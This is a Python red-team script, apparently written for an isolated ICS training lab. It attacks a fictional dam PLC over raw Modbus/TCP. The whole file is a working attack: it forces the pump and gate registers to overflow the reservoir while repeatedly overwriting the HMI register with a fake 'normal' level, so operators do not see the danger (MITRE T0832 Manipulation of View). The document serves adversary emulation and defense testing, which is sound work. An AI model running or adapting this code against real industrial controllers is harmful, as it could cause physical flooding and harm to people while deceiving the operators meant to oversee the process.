#!/usr/bin/env python3
"""
RED TEAM — Attack 2: Manipulation of View.

MITRE ATT&CK for ICS: T0832 Manipulation of View (with T0831/T0855 for the
underlying command writes).

Attack 1 forced the reservoir out of band but did nothing to hide it. Attack 2
drives the process out of band AND falsifies what the operator sees, so the
incident unfolds silently:

  * FC06 force pump=1 (reg 1) and gate=0 (reg 2), held -> the TRUE level
    (reg 0) climbs past the danger line, exactly like Attack 1.
  * FC06 continuously overwrite the REPORTED / HMI register (reg 5) with a
    frozen "normal" value, faster than the PLC re-mirrors the truth, so the
    operator's screen keeps showing a safe level while the dam overflows.

The gap between reg 0 (true) and reg 5 (reported) IS the lie. A Modbus write
IDS still sees the writes, but cannot tell the HMI is being deceived — that
takes an independent physics check (Defense #2).

Everything printed is REAL: true/reported values are read back over Modbus.

Written for Python 3.6.3 (ControlThings VM). Stdlib only, raw-socket Modbus.

Usage (on the ControlThings VM):
    python3 attack2_manipulation_of_view.py 192.168.84.153
    python3 attack2_manipulation_of_view.py 192.168.84.153 --hold 25 --fake 50
"""

import argparse
import socket
import struct
import sys
import time


R_LEVEL, R_PUMP, R_GATE, R_SP_LOW, R_SP_HIGH, R_LEVEL_HMI = 0, 1, 2, 3, 4, 5
DANGER_LEVEL = 90.0


class ModbusError(Exception):
    pass


def _recv_exactly(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ModbusError("connection closed mid-response")
        buf += chunk
    return buf


def _txn(sock, pdu, tid, unit):
    mbap = struct.pack(">HHHB", tid, 0, len(pdu) + 1, unit)
    sock.sendall(mbap + pdu)
    header = _recv_exactly(sock, 6)
    _tid, _proto, length = struct.unpack(">HHH", header)
    body = _recv_exactly(sock, length)
    fc = body[1]
    if fc & 0x80:
        raise ModbusError("Modbus exception, code %d" % body[2])
    return body


def read_holding(sock, start, count, unit=1, tid=1):
    body = _txn(sock, struct.pack(">BHH", 0x03, start, count), tid, unit)
    byte_count = body[2]
    data = body[3:3 + byte_count]
    return [struct.unpack(">H", data[i:i + 2])[0] for i in range(0, len(data), 2)]


def write_single(sock, addr, value, unit=1, tid=1):
    _txn(sock, struct.pack(">BHH", 0x06, addr, value & 0xFFFF), tid, unit)


def main():
    ap = argparse.ArgumentParser(description="Attack 2: Manipulation of View (T0832).")
    ap.add_argument("host", nargs="?", default="192.168.84.153",
                    help="dam PLC IP (default 192.168.84.153)")
    ap.add_argument("--port", type=int, default=5020, help="Modbus/TCP port")
    ap.add_argument("--unit", type=int, default=1, help="Modbus unit/device id")
    ap.add_argument("--hold", type=float, default=25.0,
                    help="max seconds to run the attack")
    ap.add_argument("--interval", type=float, default=0.03,
                    help="seconds between spoof writes (keep < PLC tick)")
    ap.add_argument("--fake", type=float, default=None,
                    help="fake level %% to show the operator "
                         "(default: freeze the current reported value)")
    args = ap.parse_args()

    print("=" * 66)
    print(" RED TEAM — Attack 2: Manipulation of View (T0832)")
    print(" Target %s:%d  (generic fictional dam, isolated lab)" % (args.host, args.port))
    print("=" * 66)

    s = socket.create_connection((args.host, args.port), timeout=3.0)
    s.settimeout(3.0)
    try:
        pre = read_holding(s, 0, 6, unit=args.unit, tid=1)
        true0 = pre[R_LEVEL] / 10.0
        rep0 = pre[R_LEVEL_HMI] / 10.0
        fake = args.fake if args.fake is not None else rep0
        fake_r = int(round(fake * 10))
        print("\n[*] Pre-attack: true level=%.1f%%  reported=%.1f%%" % (true0, rep0))
        print("[*] Operator will be frozen at a fake 'normal' reading of %.1f%%\n" % fake)

        t0 = time.time()
        tid = 10
        overflow = False
        last_print = 0.0
        while time.time() - t0 < args.hold:
            # drive the real process up
            write_single(s, R_PUMP, 1, unit=args.unit, tid=tid)
            write_single(s, R_GATE, 0, unit=args.unit, tid=tid + 1)
            # falsify the operator's view
            write_single(s, R_LEVEL_HMI, fake_r, unit=args.unit, tid=tid + 2)
            tid += 3

            now = read_holding(s, 0, 6, unit=args.unit, tid=tid)
            tid += 1
            true = now[R_LEVEL] / 10.0
            reported = now[R_LEVEL_HMI] / 10.0
            elapsed = time.time() - t0
            if elapsed - last_print >= 0.5:
                last_print = elapsed
                danger = "  <-- TRUE OVERFLOW (operator unaware)" \
                    if true >= DANGER_LEVEL else ""
                print("    t=%5.1fs  TRUE=%5.1f%%  operator_sees=%5.1f%%  "
                      "gap=%4.1f%%%s" % (elapsed, true, reported,
                                         true - reported, danger))
            if true >= DANGER_LEVEL:
                overflow = True
                break
            time.sleep(args.interval)

        final = read_holding(s, 0, 6, unit=args.unit, tid=9999)
        print("\n" + "-" * 66)
        if overflow:
            print("[+] ATTACK SUCCEEDED: true level %.1f%% (>= %.0f%% danger) while the"
                  % (final[R_LEVEL] / 10.0, DANGER_LEVEL))
            print("    operator HMI still reads %.1f%%. Silent overflow on an"
                  % (final[R_LEVEL_HMI] / 10.0))
            print("    undefended dam — the view was manipulated, not just the process.")
        else:
            print("[-] True level did not reach danger within --hold "
                  "(now %.1f%%, operator sees %.1f%%)."
                  % (final[R_LEVEL] / 10.0, final[R_LEVEL_HMI] / 10.0))
        print("-" * 66)
        return 0 if overflow else 2
    finally:
        s.close()


if __name__ == "__main__":
    sys.exit(main())
